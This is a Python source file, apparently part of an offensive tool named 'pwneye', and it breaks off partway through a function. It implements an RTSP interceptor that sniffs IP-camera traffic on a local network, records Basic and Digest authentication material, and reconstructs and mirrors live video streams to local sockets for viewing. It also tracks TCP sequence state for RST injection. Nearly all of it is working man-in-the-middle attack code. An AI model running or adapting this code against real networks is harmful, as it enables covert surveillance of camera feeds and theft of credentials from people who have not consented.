from __future__ import annotations

import base64
import ipaddress
import os
import queue
import re
import socket
import struct
import tempfile
import threading
import time

from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Iterable
from urllib.parse import urlparse

from scapy.all import AsyncSniffer, Ether, IP, Raw, TCP, UDP

from pwneye.core.network.rtsp import _parse_www_authenticate
from pwneye.core.network.scapy_compat import ensure_bpf_recursion_safe


_REQUEST_LINE = re.compile(r"^([A-Z_]+)\s+(\S+)\s+RTSP/\d+\.\d+$")
_RESPONSE_LINE = re.compile(r"^RTSP/\d+\.\d+\s+(\d{3})\s*(.*)$")

MIRROR_PREBUFFER_MAX_BYTES = 8 * 1024 * 1024
MIRROR_PREBUFFER_MAX_PACKETS = 4096

_RTSP_CONTROL_PORTS = frozenset({554, 8554, 10554})

_RTSP_METHODS = (
    "OPTIONS",
    "DESCRIBE",
    "ANNOUNCE",
    "SETUP",
    "PLAY",
    "PAUSE",
    "TEARDOWN",
    "GET_PARAMETER",
    "SET_PARAMETER",
    "REDIRECT",
    "RECORD",
)


class RtspMitmError(RuntimeError):
    """Raised when RTSP traffic interception cannot be started."""


@dataclass
class TransportInfo:
    kind: str
    client_port: int | None = None
    server_port: int | None = None
    interleaved: int | None = None
    interleaved_rtcp: int | None = None
    ssrc: str | None = None
    raw: str = ""


@dataclass
class MediaTrack:
    index: int
    media: str
    port: int
    proto: str
    payload_types: list[int] = field(default_factory=list)
    control: str | None = None
    codec: str = ""
    transport: TransportInfo | None = None
    local_port: int | None = None
    media_seen: bool = False


@dataclass
class MirrorSink:
    path: str
    ports: list[int]
    sender: socket.socket


@dataclass
class RtspSession:
    key: tuple[str, str, int]
    client_ip: str
    camera_ip: str
    client_port: int
    camera_port: int = 554
    url: str | None = None
    sdp: str | None = None
    tracks: list[MediaTrack] = field(default_factory=list)
    cseq_requests: dict[Any, tuple[str, str]] = field(default_factory=dict)
    pending_setup: dict[Any, str] = field(default_factory=dict)
    pending_transports: list[tuple[str, str]] = field(default_factory=list)
    active: bool = False
    ready_emitted: bool = False
    mirror_active: bool = False
    mirror_track_index: int | None = None
    prebuffer: list[tuple[int, bytes]] = field(default_factory=list)
    prebuffer_bytes: int = 0
    sdp_path: str | None = None
    sinks: list[MirrorSink] = field(default_factory=list)
    session_announced: bool = False
    media_without_sdp_warned: bool = False
    media_unmatched_warned: bool = False
    updated_at: float = 0.0
    udp_rtp_seen: dict[tuple[int, int, int, int], float] = field(default_factory=dict)

    def close_mirror(self) -> None:
        for sink in self.sinks:
            try:
                sink.sender.close()
            except OSError:
                pass
            try:
                Path(sink.path).unlink(missing_ok=True)
            except OSError:
                pass
        self.sinks.clear()
        self.prebuffer.clear()
        self.prebuffer_bytes = 0
        self.mirror_active = False
        self.mirror_track_index = None
        self.sdp_path = None
        self.udp_rtp_seen.clear()


@dataclass
class _TcpFlow:
    next_seq: int | None = None
    latest_seq: int | None = None
    segments: dict[int, bytes] = field(default_factory=dict)
    buffer: bytearray = field(default_factory=bytearray)
    interleaved_mode: bool = False
    interleaved_channels: set[int] = field(default_factory=set)
    rtsp_seen: bool = False
    last_seen: float = 0.0

    def reset(self, seq: int) -> None:
        """
        Reset parser state when a SYN starts a new connection reusing the
        same TCP 4-tuple.
        """
        self.next_seq = seq + 1
        self.latest_seq = seq + 1
        self.segments.clear()
        self.buffer.clear()
        self.interleaved_mode = False
        self.interleaved_channels.clear()
        self.rtsp_seen = False
        self.last_seen = time.monotonic()

    def observe(self, seq: int, payload: bytes, flags: int = 0) -> None:
        """
        Track a TCP segment including pure ACKs/SYN/FIN so RST injection can
        use a sequence number inside the peer receive window.
        """
        syn = bool(flags & 0x02)
        fin = bool(flags & 0x01)
        if syn:
            data_seq = seq + 1
            if self.next_seq is None:
                self.next_seq = seq
            if self.next_seq == seq:
                self.next_seq = seq + 1
        else:
            data_seq = seq
            if self.next_seq is None:
                self.next_seq = seq

        if payload:
            self.feed(data_seq, payload)

        end = data_seq + len(payload) + (1 if fin else 0)
        if self.latest_seq is None or end > self.latest_seq:
            self.latest_seq = end
        self.last_seen = time.monotonic()

    def feed(self, seq: int, data: bytes) -> None:
        if not data:
            return
        if self.next_seq is None:
            self.next_seq = seq

        end = seq + len(data)
        if self.latest_seq is None or end > self.latest_seq:
            self.latest_seq = end
        if end <= self.next_seq:
            return

        if seq < self.next_seq:
            data = data[self.next_seq - seq:]
            seq = self.next_seq

        if seq == self.next_seq:
            self._append_contiguous(data)
            return

        existing = self.segments.get(seq)
        if existing is None or len(data) > len(existing):
            self.segments[seq] = data

        if len(self.segments) >= 2:
            # A single missing TCP segment can otherwise stall a live
            # interleaved RTP/RTSP flow forever. Skip forward to the next
            # available segment; the RTSP parser will resynchronize on the
            # next interleaved frame boundary.
            self._skip_gap()

    def _append_contiguous(self, chunk: bytes) -> None:
        self.buffer.extend(chunk)
        self.next_seq = (self.next_seq or 0) + len(chunk)
        if self.latest_seq is None or self.next_seq > self.latest_seq:
            self.latest_seq = self.next_seq
        while self.next_seq in self.segments:
            following = self.segments.pop(self.next_seq)
            self.buffer.extend(following)
            self.next_seq += len(following)

    def _skip_gap(self) -> None:
        while self.segments:
            earliest = min(self.segments)
            if earliest > (self.next_seq or 0):
                self.next_seq = earliest
            chunk = self.segments.pop(earliest)
            self._append_contiguous(chunk)
        if len(self.segments) > 64:
            # Keep memory bounded on pathological traffic.
            for key in sorted(self.segments)[:-32]:
                self.segments.pop(key, None)


def parse_transport_header(value: str) -> TransportInfo | None:
    """
    Parse an RTSP Transport header into a normalized description.
    """
    if not value:
        return None

    candidate = value.split(",")[0].strip()
    if not candidate:
        return None

    tokens = [token.strip() for token in candidate.split(";")]
    proto = tokens[0].upper() if tokens else ""
    params: dict[str, str] = {}

    for token in tokens[1:]:
        if not token:
            continue
        if "=" in token:
            key, val = token.split("=", 1)
            params[key.strip().lower()] = val.strip().strip('"')
        else:
            params[token.strip().lower()] = ""

    def parse_port(name: str) -> int | None:
        raw = params.get(name)
        if not raw:
            return None
        match = re.match(r"(\d+)", raw)
        if match is None:
            return None
        try:
            return int(match.group(1))
        except ValueError:
            return None

    interleaved = None
    interleaved_rtcp = None
    if "interleaved" in params:
        match = re.match(r"(\d+)(?:-(\d+))?", params["interleaved"])
        if match:
            interleaved = int(match.group(1))
            if match.group(2):
                interleaved_rtcp = int(match.group(2))

    is_tcp = "TCP" in proto or interleaved is not None
    kind = "tcp" if is_tcp else "udp"

    return TransportInfo(
        kind=kind,
        client_port=parse_port("client_port"),
        server_port=parse_port("server_port"),
        interleaved=interleaved,
        interleaved_rtcp=interleaved_rtcp,
        ssrc=params.get("ssrc"),
        raw=candidate,
    )


def _normalize_url(raw_url: str, camera_ip: str, camera_port: int) -> str:
    if raw_url.startswith("rtsp://"):
        parsed = urlparse(raw_url)
        path = parsed.path or "/"
        if parsed.query:
            path = f"{path}?{parsed.query}"
        host = parsed.hostname or camera_ip
        port = parsed.port or camera_port
        return f"rtsp://{host}:{port}{path}"

    path = raw_url if raw_url.startswith("/") else f"/{raw_url}"
    return f"rtsp://{camera_ip}:{camera_port}{path}"


def _header_int(headers: dict[str, str], name: str, default: int = 0) -> int:
    raw = headers.get(name, "")
    try:
        return int(str(raw).strip())
    except (TypeError, ValueError):
        return default


def _parse_sdp_tracks(sdp: str) -> list[MediaTrack]:
    tracks: list[MediaTrack] = []
    current: MediaTrack | None = None

    for raw_line in sdp.splitlines():
        line = raw_line.strip()
        if not line:
            continue

        if line.startswith("m="):
            parts = line[2:].split()
            if len(parts) < 3:
                current = None
                continue
            media = parts[0]
            try:
                port = int(parts[1])
            except ValueError:
                port = 0
            proto = parts[2]
            payload_types: list[int] = []
            for value in parts[3:]:
                try:
                    payload_types.append(int(value))
                except ValueError:
                    continue
            current = MediaTrack(
                index=len(tracks),
                media=media,
                port=port,
                proto=proto,
                payload_types=payload_types,
            )
            tracks.append(current)
            continue

        if current is not None and line.startswith("a=control:"):
            current.control = line[len("a=control:"):].strip()
            continue

        if current is not None and line.startswith("a=rtpmap:") and not current.codec:
            value = line[len("a=rtpmap:"):].strip()
            parts = value.split(None, 1)
            if len(parts) == 2:
                encoding = parts[1].split("/", 1)[0].strip().lower()
                if encoding:
                    current.codec = encoding

    return tracks


_AUDIO_ONLY_PAYLOAD_TYPES = frozenset(
    {0, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18}
)
_VIDEO_STATIC_PAYLOAD_TYPES = frozenset({25, 26, 28, 31, 32, 34})
_VIDEO_EVIDENCE_PACKETS = 3
_VIDEO_EVIDENCE_WINDOW = 5.0
_MIDSTREAM_REARM_SECONDS = 5.0


def _rtp_media_payload(payload: bytes) -> bytes | None:
    """
    Return the RTP payload after CSRC/extension/padding handling, or None if
    the datagram is not a plausible RTP media packet.
    """
    if len(payload) < 12 or (payload[0] >> 6) != 2:
        return None
    if 192 <= payload[1] <= 223:
        return None
    offset = 12 + 4 * (payload[0] & 0x0F)
    if offset > len(payload):
        return None
    if payload[0] & 0x10:
        if offset + 4 > len(payload):
            return None
        extension_words = int.from_bytes(payload[offset + 2:offset + 4], "big")
        offset += 4 + 4 * extension_words
        if offset > len(payload):
            return None
    media = payload[offset:]
    if payload[0] & 0x20:
        if not media:
            return None
        padding = media[-1]
        if padding == 0 or padding > len(media):
            return None
        media = media[:-padding]
    return media


def _h264_rtp_evidence(media: bytes) -> int:
    if len(media) < 4:
        return 0
    first = media[0]
    if first & 0x80:
        return 0
    nal_type = first & 0x1F
    if 1 <= nal_type <= 23:
        return 1 if len(media) >= 6 else 0
    if nal_type in (24, 25):
        inner = media[1:]
        if len(inner) < 4:
            return 0
        if nal_type == 24:
            size = int.from_bytes(inner[:2], "big")
            if size <= 0 or size > len(inner) - 2:
                return 0
            inner_first = inner[2]
            if inner_first & 0x80:
                return 0
            return 2 if 1 <= (inner_first & 0x1F) <= 23 else 0
        return 0
    if nal_type in (28, 29):
        if len(media) < 4:
            return 0
        fu_header = media[1]
        if fu_header & 0x20:
            return 0
        original_type = fu_header & 0x1F
        if not (1 <= original_type <= 23):
            return 0
        start = bool(fu_header & 0x80)
        end = bool(fu_header & 0x40)
        return 2 if not (start and end) else 0
    return 0


def _h265_rtp_evidence(media: bytes) -> int:
    if len(media) < 5:
        return 0
    first = media[0]
    second = media[1]
    if first & 0x80:
        return 0
    # Most camera streams use nuh_layer_id == 0 and temporal id 1..7.
    if first & 0x01 or not (1 <= second <= 7):
        return 0
    nal_type = (first >> 1) & 0x3F
    if 0 <= nal_type <= 40:
        return 1 if len(media) >= 6 else 0
    if nal_type in (48, 49):
        if len(media) < 4:
            return 0
        fu_header = media[2]
        original_type = fu_header & 0x3F
        if not (0 <= original_type <= 40):
            return 0
        start = bool(fu_header & 0x80)
        end = bool(fu_header & 0x40)
        return 2 if not (start and end) else 0
    return 0


def _video_rtp_evidence(payload: bytes) -> int:
    """
    Return a generic video-evidence score for an RTP payload: 2 for a strong
    video signature (static video payload types, MPEG-TS sync, H.264/H.265
    fragmentation/aggregation packets), 1 for a plausible single-NAL video
    packet, 0 otherwise.
    """
    media = _rtp_media_payload(payload)
    if not media:
        return 0
    payload_type = payload[1] & 0x7F
    if payload_type in _AUDIO_ONLY_PAYLOAD_TYPES:
        return 0
    if payload_type in _VIDEO_STATIC_PAYLOAD_TYPES:
        return 2 if len(media) >= 16 else 0
    if payload_type == 33:
        return 2 if len(media) >= 4 and media[0] == 0x47 else 0
    if len(media) >= 376 and media[0] == 0x47 and media[188] == 0x47:
        return 2
    return max(_h264_rtp_evidence(media), _h265_rtp_evidence(media))


def _looks_like_video_rtp_payload(payload: bytes) -> bool:
    return _video_rtp_evidence(payload) > 0


def build_local_sdp(
    sdp: str,
    local_ports: list[int],
    include_indices: set[int] | None = None,
) -> str:
    """
    Build a localhost SDP that exposes the intercepted RTP tracks on local UDP ports.
    When include_indices is provided, media sections outside that set are omitted.
    """
    lines = [line.strip() for line in sdp.replace("\r\n", "\n").split("\n") if line.strip()]
    has_session_c = any(line.startswith("c=") for line in lines[: _first_media_index(lines)])
    output: list[str] = []
    media_index = -1
    inserted_session_c = False
    skipping = False

    for line in lines:
        if line.startswith("m="):
            media_index += 1
            skipping = include_indices is not None and media_index not in include_indices
            if skipping:
                continue
            parts = line[2:].split()
            if len(parts) >= 2 and 0 <= media_index < len(local_ports):
                parts[1] = str(local_ports[media_index])
            output.append("m=" + " ".join(parts))
            continue

        if skipping:
            continue

        if line.startswith("c="):
            output.append("c=IN IP4 127.0.0.1")
            continue

        if line.startswith("a=control:"):
            # Local SDP files are consumed directly by ffmpeg; control URLs
            # are only meaningful for RTSP sessions.
            continue

        output.append(line)

        if (
            media_index < 0
            and line.startswith("t=")
            and not has_session_c
            and not inserted_session_c
        ):
            output.append("c=IN IP4 127.0.0.1")
            inserted_session_c = True

    if not has_session_c and not inserted_session_c:
        output.insert(0, "c=IN IP4 127.0.0.1")

    return "\r\n".join(output) + "\r\n"


def _first_media_index(lines: list[str]) -> int:
    for index, line in enumerate(lines):
        if line.startswith("m="):
            return index
    return len(lines)


class RtspInterceptor:
    """
    Sniff RTSP/RTP traffic for a camera, capture authentication material and
    mirror active media sessions to local UDP sockets.
    """

    def __init__(
        self,
        *,
        interface_names: Iterable[str],
        camera_ip: str | None,
        viewer_ip: str | None,
        local_subnet: ipaddress.IPv4Network | str | None = None,
        ignored_ips: Iterable[str] = (),
        local_macs: Iterable[str] = (),
        events: queue.Queue | None = None,
    ) -> None:
        self.interface_names = list(interface_names)
        self.camera_ip = camera_ip  # None means monitor every local RTSP camera
        self.viewer_ip = viewer_ip  # None means all hosts on the subnet
        self.local_subnet = (
            ipaddress.IPv4Network(local_subnet) if local_subnet is not None else None
        )
        self.ignored_ips = {str(ip) for ip in ignored_ips if ip}
        self.local_macs = {str(mac).lower() for mac in local_macs if mac}
        self.events: queue.Queue = events if events is not None else queue.Queue()

        self._lock = threading.RLock()
        self._stop_event = threading.Event()
        self._sniffers: list[AsyncSniffer] = []
        self._flows: dict[tuple[str, int, str, int], _TcpFlow] = {}
        self._sessions: dict[tuple[str, str, int], RtspSession] = {}

        self._basic_seen: set[tuple[str, str, str]] = set()
        self._digest_seen: set[tuple[str, str, str, str, str, str]] = set()
        self._midstream_warned: set[tuple[str, str, str]] = set()
        self._midstream_suppressed_until: dict[tuple[str, str, str], float] = {}
        self._fresh_connections: dict[tuple[str, str], float] = {}
        self._connect_event_seen: dict[tuple[str, Any, int], float] = {}
        self._flow_roles: dict[tuple[str, int, str, int], tuple[str, str]] = {}
        self._rtsp_pairs: set[tuple[str, str]] = set()
        self._video_pairs: set[tuple[str, str]] = set()
        self._video_candidates: dict[
            tuple[str, str, int, int], tuple[int, int, float]
        ] = {}
        self._ip_fragments: dict[tuple[str, str, int, int], dict[str, Any]] = {}
        self._started = False

    # ------------------------------------------------------------------
    # Lifecycle
    # ------------------------------------------------------------------

    def start(self) -> None:
        if self._started:
            return
        ensure_bpf_recursion_safe()
        self._stop_event.clear()

        for interface_name in self.interface_names:
            if self.camera_ip is None:
                if self.viewer_ip:
                    if self.local_subnet is not None:
                        bpf_filter = (
                            f"host {self.viewer_ip} and net {self.local_subnet} "
                            "and (tcp or udp)"
                        )
                    else:
                        bpf_filter = f"host {self.viewer_ip} and (tcp or udp)"
                elif self.local_subnet is not None:
                    bpf_filter = f"net {self.local_subnet} and (tcp or udp)"
                else:
                    bpf_filter = "tcp or udp"
            elif self.viewer_ip:
                bpf_filter = f"host {self.camera_ip} and host {self.viewer_ip}"
            elif self.local_subnet is not None:
                bpf_filter = f"host {self.camera_ip} and net {self.local_subnet}"
            else:
                bpf_filter = f"host {self.camera_ip}"
            try:
                sniffer = AsyncSniffer(
                    iface=interface_name,
                    filter=bpf_filter,
                    prn=self._on_packet,
                    store=False,
                )
                sniffer.start()
            except Exception as exc:
                self.stop()
                raise RtspMitmError(
                    f"Unable to capture RTSP traffic on interface {interface_name}: {exc}"
                ) from exc
            self._sniffers.append(sniffer)

        self._started = True

    def stop(self) -> None:
        self._stop_event.set()
        for sniffer in self._sniffers:
            try:
                sniffer.stop()
            except Exception:
                pass
        self._sniffers.clear()
        self._started = False

    def shutdown(self) -> None:
        self.stop()
        self._stop_event.set()
        with self._lock:
            for session in self._sessions.values():
                try:
                    session.close_mirror()
                except Exception:
                    pass

    def close_session_mirror(self, session: RtspSession) -> None:
        with self._lock:
            session.close_mirror()

    # ------------------------------------------------------------------
    # Event helpers
    # ------------------------------------------------------------------

    def _emit(self, event: dict[str, Any]) -> None:
        self.events.put(event)

    # ------------------------------------------------------------------
    # Packet capture
    # ------------------------------------------------------------------

    def _allow_peer(self, peer_ip: str) -> bool:
        """
        Ignore traffic between the camera and hosts that cannot be the local
        viewer (e.g. the camera's cloud/P2P connections to internet servers).
        """
        if not peer_ip or peer_ip == self.camera_ip:
            return False
        if self.viewer_ip is not None:
            return peer_ip == self.viewer_ip
        if peer_ip in self.ignored_ips:
            return False
        if self.local_subnet is not None:
            try:
                return ipaddress.IPv4Address(peer_ip) in self.local_subnet
            except ValueError:
                return False
        return True

    def _allow_network_pair(self, src_ip: str, dst_ip: str) -> bool:
        """
        Return True when both endpoints belong to the monitored local network
        in whole-network mode.
        """
        if not src_ip or not dst_ip or src_ip == dst_ip:
            return False
        if src_ip in self.ignored_ips or dst_ip in self.ignored_ips:
            return False
        if self.viewer_ip is not None and self.viewer_ip not in (src_ip, dst_ip):
            return False
        if self.local_subnet is not None:
            try:
                if ipaddress.IPv4Address(src_ip) not in self.local_subnet:
                    return False
                if ipaddress.IPv4Address(dst_ip) not in self.local_subnet:
                    return False
            except ValueError:
                return False
        return True

    @staticmethod
    def _looks_like_rtsp_payload(payload: bytes) -> bool:
        if not payload:
            return False
        if b"RTSP/" in payload:
            return True
        for method in _RTSP_METHODS:
            prefix = method.encode("ascii") + b" "
            if payload.startswith(prefix):
                return True
        return False

    def _remember_rtsp_pair(self, client_ip: str, camera_ip: str) -> None:
        if self.camera_ip is not None:
            return
        if not client_ip or not camera_ip or client_ip == camera_ip:
            return
        with self._lock:
            self._rtsp_pairs.add((client_ip, camera_ip))

    def _remember_flow_role(
        self,
        key: tuple[str, int, str, int],
        *,
        client_ip: str,
        camera_ip: str,
    ) -> None:
        if self.camera_ip is not None:
            return
        reverse = (key[2], key[3], key[0], key[1])
        with self._lock:
            self._flow_roles[key] = (client_ip, camera_ip)
            self._flow_roles[reverse] = (client_ip, camera_ip)
            if client_ip and camera_ip and client_ip != camera_ip:
                self._rtsp_pairs.add((client_ip, camera_ip))

    def _flow_camera_direction(
        self,
        key: tuple[str, int, str, int],
    ) -> bool | None:
        if self.camera_ip is not None:
            return key[0] == self.camera_ip
        with self._lock:
            role = self._flow_roles.get(key)
            if role is not None:
                return key[0] == role[1]
            src_ip, _src_port, dst_ip, _dst_port = key
            for session in self._sessions.values():
                if session.camera_ip == src_ip and session.client_ip == dst_ip:
                    return True
                if session.camera_ip == dst_ip and session.client_ip == src_ip:
                    return False
        return None

    def _has_rtsp_evidence(self, client_ip: str, camera_ip: str) -> bool:
        """
        Return True only when an RTSP/video session context exists for the
        pair. In whole-network mode, unrelated RTP-like UDP/TCP traffic (for
        example Amazon Echo calls) must not be classified as camera media.
        """
        if self.camera_ip is not None:
            return True
        if not client_ip or not camera_ip or client_ip == camera_ip:
            return False
        with self._lock:
            if (
                (client_ip, camera_ip) in self._rtsp_pairs
                or (client_ip, camera_ip) in self._video_pairs
            ):
                return True
            return any(
                session.client_ip == client_ip
                and session.camera_ip == camera_ip
                for session in self._sessions.values()
            )

    def _observe_unverified_udp_rtp(
        self,
        src_ip: str,
        src_port: int,
        dst_ip: str,
        dst_port: int,
        payload: bytes,
    ) -> bool:
        """
        Detect active video RTP between a pair with no observed RTSP control
        traffic (for example a stream started before interception). A few
        consecutive video-looking packets for the same RTP flow are required
        so unrelated RTP-like traffic (Echo/Alexa audio, etc.) is not tracked.
        """
        del src_port, dst_port
        evidence = _video_rtp_evidence(payload)
        if evidence <= 0:
            return False
        ssrc = int.from_bytes(payload[8:12], "big")
        payload_type = payload[1] & 0x7F
        key = (src_ip, dst_ip, ssrc, payload_type)
        now = time.monotonic()
        with self._lock:
            pair = (dst_ip, src_ip)
            if pair in self._video_pairs:
                return True
            strong, weak, first_seen = self._video_candidates.get(
                key, (0, 0, now)
            )
            if now - first_seen > _VIDEO_EVIDENCE_WINDOW:
                strong, weak, first_seen = 0, 0, now
            if evidence >= 2:
                strong += 1
            else:
                weak += 1
            self._video_candidates[key] = (strong, weak, first_seen)
            if len(self._video_candidates) > 512:
                cutoff = now - _VIDEO_EVIDENCE_WINDOW
                stale = [
                    candidate
                    for candidate, (_strong, _weak, started) in self._video_candidates.items()
                    if started < cutoff
                ]
                for candidate in stale:
                    self._video_candidates.pop(candidate, None)
                if len(self._video_candidates) > 512:
                    for candidate in list(self._video_candidates)[
                        : len(self._video_candidates) - 512
                    ]:
                        self._video_candidates.pop(candidate, None)
            if strong >= _VIDEO_EVIDENCE_PACKETS or weak >= 8:
                self._video_pairs.add(pair)
                self._video_candidates.pop(key, None)
                return True
        return False

    def _prune_network_flows(self) -> None:
        if self.camera_ip is not None or len(self._flows) <= 2048:
            return
        now = time.monotonic()
        with self._lock:
            removable = [
                (flow.last_seen, key)
                for key, flow in self._flows.items()
                if not flow.rtsp_seen
                and not flow.interleaved_mode
                and key not in self._flow_roles
                and (now - flow.last_seen) > 10.0
            ]
            removable.sort()
            for _seen, key in removable[: len(self._flows) - 1024]:
                self._flows.pop(key, None)
                self._flow_roles.pop(key, None)

    def _on_packet(self, packet) -> None:
        try:
            ip_layer = packet.getlayer(IP)
            if ip_layer is None:
                return
            src_ip = str(ip_layer.src)
            dst_ip = str(ip_layer.dst)

            if self.camera_ip is not None:
                if src_ip == self.camera_ip:
                    peer_ip = dst_ip
                elif dst_ip == self.camera_ip:
                    peer_ip = src_ip
                else:
                    return
                if not self._allow_peer(peer_ip):
                    return
            elif not self._allow_network_pair(src_ip, dst_ip):
                return
            if self.local_macs:
                ether_layer = packet.getlayer(Ether)
                if ether_layer is not None and str(ether_layer.src).lower() in self.local_macs:
                    # Ignore our own forwarded copies captured on the way out.
                    return

            tcp_layer = packet.getlayer(TCP)
            if tcp_layer is not None:
                raw_layer = packet.getlayer(Raw)
                payload = bytes(raw_layer.load) if raw_layer is not None else b""
                flags = int(tcp_layer.flags)
                sport = int(tcp_layer.sport)
                dport = int(tcp_layer.dport)
                if self.camera_ip is None:
                    if (
                        dport in _RTSP_CONTROL_PORTS
                        and sport not in _RTSP_CONTROL_PORTS
                    ):
                        self._remember_rtsp_pair(src_ip, dst_ip)
                    elif (
                        sport in _RTSP_CONTROL_PORTS
                        and dport not in _RTSP_CONTROL_PORTS
                    ):
                        self._remember_rtsp_pair(dst_ip, src_ip)
                if flags & 0x02 and not flags & 0x10:
                    now = time.monotonic()
                    target_camera = None
                    if self.camera_ip is not None:
                        if src_ip != self.camera_ip and dst_ip == self.camera_ip:
                            target_camera = self.camera_ip
                    else:
                        target_camera = dst_ip
                    if target_camera is not None:
                        rtsp_like_port = dport in _RTSP_CONTROL_PORTS
                        if self.camera_ip is not None or rtsp_like_port:
                            self._fresh_connections[(src_ip, target_camera)] = now
                        if rtsp_like_port:
                            event_key = (src_ip, target_camera, dport)
                            last_emit = self._connect_event_seen.get(event_key, 0.0)
                            if now - last_emit >= 0.5:
                                self._connect_event_seen[event_key] = now
                                self._emit({
                                    "type": "connect",
                                    "client_ip": src_ip,
                                    "camera_ip": target_camera,
                                    "port": dport,
                                })
                key = (src_ip, sport, dst_ip, dport)
                if self.camera_ip is None:
                    reverse_key = (dst_ip, dport, src_ip, sport)
                    with self._lock:
                        pair_known = (
                            (src_ip, dst_ip) in self._rtsp_pairs
                            or (dst_ip, src_ip) in self._rtsp_pairs
                            or (src_ip, dst_ip) in self._video_pairs
                            or (dst_ip, src_ip) in self._video_pairs
                        )
                    flow_known = (
                        key in self._flows
                        or key in self._flow_roles
                        or reverse_key in self._flow_roles
                        or sport in _RTSP_CONTROL_PORTS
                        or dport in _RTSP_CONTROL_PORTS
                        or pair_known
                        or (bool(payload) and self._looks_like_rtsp_payload(payload))
                    )
                    if not flow_known:
                        # Do not track unrelated local TCP traffic in
                        # whole-network mode.
                        return
                flow = self._flows.get(key)
                if flow is None:
                    flow = _TcpFlow()
                    self._flows[key] = flow
                elif flags & 0x02 and not flags & 0x10:
                    flow.reset(int(tcp_layer.seq))
                flow.observe(
                    int(tcp_layer.seq),
                    payload,
                    flags,
                )
                if payload:
                    self._drain_tcp_flow(key, flow)
                if self.camera_ip is None and len(self._flows) > 2048:
                    self._prune_network_flows()
                return

            if int(ip_layer.proto) == 17 and self.camera_ip is None:
                frag_offset = int(ip_layer.frag or 0)
                more_fragments = bool(int(ip_layer.flags) & 0x1)
                if not self._has_rtsp_evidence(dst_ip, src_ip):
                    if frag_offset == 0:
                        datagram = bytes(ip_layer.payload)
                        if len(datagram) >= 8:
                            src_port, dst_port, udp_len, _checksum = struct.unpack(
                                "!HHHH", datagram[:8]
                            )
                            end = (
                                udp_len
                                if 8 <= udp_len <= len(datagram)
                                else len(datagram)
                            )
                            self._observe_unverified_udp_rtp(
                                src_ip,
                                int(src_port),
                                dst_ip,
                                int(dst_port),
                                datagram[8:end],
                            )
                    if not self._has_rtsp_evidence(dst_ip, src_ip):
                        return
                    if frag_offset or more_fragments:
                        # First fragment was only inspected, not reassembled.
                        return

            if (
                int(ip_layer.proto) == 17
                and (self.camera_ip is None or src_ip == self.camera_ip)
            ):
                frag_offset = int(ip_layer.frag or 0)
                more_fragments = bool(int(ip_layer.flags) & 0x1)
                if frag_offset or more_fragments:
                    datagram = self._reassemble_ipv4_fragment(
                        src_ip, dst_ip, ip_layer
                    )
                    if datagram is None or len(datagram) < 8:
                        return
                    src_port, dst_port, udp_len, _checksum = struct.unpack(
                        "!HHHH", datagram[:8]
                    )
                    end = udp_len if 8 <= udp_len <= len(datagram) else len(datagram)
                    self._handle_udp_rtp(
                        src_ip,
                        int(src_port),
                        dst_ip,
                        int(dst_port),
                        datagram[8:end],
                    )
                    return

            udp_layer = packet.getlayer(UDP)
            if udp_layer is not None and (
                self.camera_ip is None or src_ip == self.camera_ip
            ):
                raw_layer = packet.getlayer(Raw)
                if raw_layer is None:
                    return
                self._handle_udp_rtp(
                    src_ip,
                    int(udp_layer.sport),
                    dst_ip,
                    int(udp_layer.dport),
                    bytes(raw_layer.load),
                )
        except Exception:
            # Capture callbacks must never kill the sniffer thread.
            pass

    def _reassemble_ipv4_fragment(
        self,
        src_ip: str,
        dst_ip: str,
        ip_layer,
    ) -> bytes | None:
        now = time.monotonic()
        if len(self._ip_fragments) > 32:
            expired = [
                key
                for key, entry in self._ip_fragments.items()
                if now - float(entry.get("first", now)) > 5.0
            ]
            for key in expired:
                self._ip_fragments.pop(key, None)
            if len(self._ip_fragments) > 128:
                oldest = min(
                    self._ip_fragments,
                    key=lambda key: float(self._ip_fragments[key].get("first", now)),
                )
                self._ip_fragments.pop(oldest, None)

        key = (
            src_ip,
            dst_ip,
            int(getattr(ip_layer, "id", 0) or 0),
            int(getattr(ip_layer, "proto", 0) or 0),
        )
        entry = self._ip_fragments.get(key)
        if entry is None:
            entry = {"first": now, "parts": {}, "total": None}
            self._ip_fragments[key] = entry
        offset = int(ip_layer.frag or 0) * 8
        more = bool(int(ip_layer.flags) & 0x1)
        fragment = bytes(ip_layer.payload)
        entry["parts"][offset] = fragment
        if not more:
            entry["total"] = offset + len(fragment)
        total = entry.get("total")
        if total is None:
            return None
        chunks: list[bytes] = []
        position = 0
        for part_offset in sorted(entry["parts"]):
            chunk = entry["parts"][part_offset]
            if part_offset != position:
                return None
            chunks.append(chunk)
            position += len(chunk)
        if position != total:
            return None
        self._ip_fragments.pop(key, None)
        return b"".join(chunks)

    def _drain_tcp_flow(self, key: tuple[str, int, str, int], flow: _TcpFlow) -> None:
        buffer = flow.buffer
        camera_direction = self._flow_camera_direction(key)
        network_unknown_direction = (
            self.camera_ip is None and camera_direction is None
        )
        while buffer:
            if (camera_direction is True or network_unknown_direction) and buffer[0] == 0x24:  # '$' interleaved RTP/RTCP frame
                if len(buffer) < 4:
                    return
                channel = buffer[1]
                length = int.from_bytes(buffer[2:4], "big")
                if channel > 31 or length < 8 or length > 65535:
                    flow.interleaved_mode = True
                    del buffer[:1]
                    self._resync_interleaved_buffer(buffer, flow.interleaved_channels or None)
                    continue
                if len(buffer) < 4 + length:
                    return
                payload = bytes(buffer[4:4 + length])
                del buffer[:4 + length]
                flow.interleaved_mode = True
                flow.interleaved_channels.add(channel)
                flow.rtsp_seen = True
                self._handle_interleaved(key, channel, payload)
                continue

            if flow.interleaved_mode:
                if self._resync_interleaved_buffer(buffer, flow.interleaved_channels or None):
                    continue
                if camera_direction is True or network_unknown_direction:
                    self._warn_midstream(key[2], key[0], "tcp")
                return

            if (
                (camera_direction is True or network_unknown_direction)
                and len(buffer) >= 5
                and not all(32 <= byte < 127 for byte in buffer[:4])
                and not buffer.startswith(b"RTSP/")
                and not _REQUEST_LINE.match(
                    bytes(buffer[:64]).split(b"\r\n", 1)[0].decode("latin-1", errors="ignore")
                )
            ):
                # The capture may start in the middle of an already active
                # interleaved RTP-over-TCP stream. Detect the first valid '$'
                # frame boundary instead of waiting forever for RTSP headers.
                if self._resync_interleaved_buffer(buffer, None):
                    flow.interleaved_mode = True
                    self._warn_midstream(key[2], key[0], "tcp")
                    continue

            header_end = buffer.find(b"\r\n\r\n")
            if header_end < 0:
                if len(buffer) > 131072:
                    del buffer[:]
                return

            header_bytes = bytes(buffer[:header_end])
            lines = header_bytes.decode("utf-8", errors="ignore").split("\r\n")
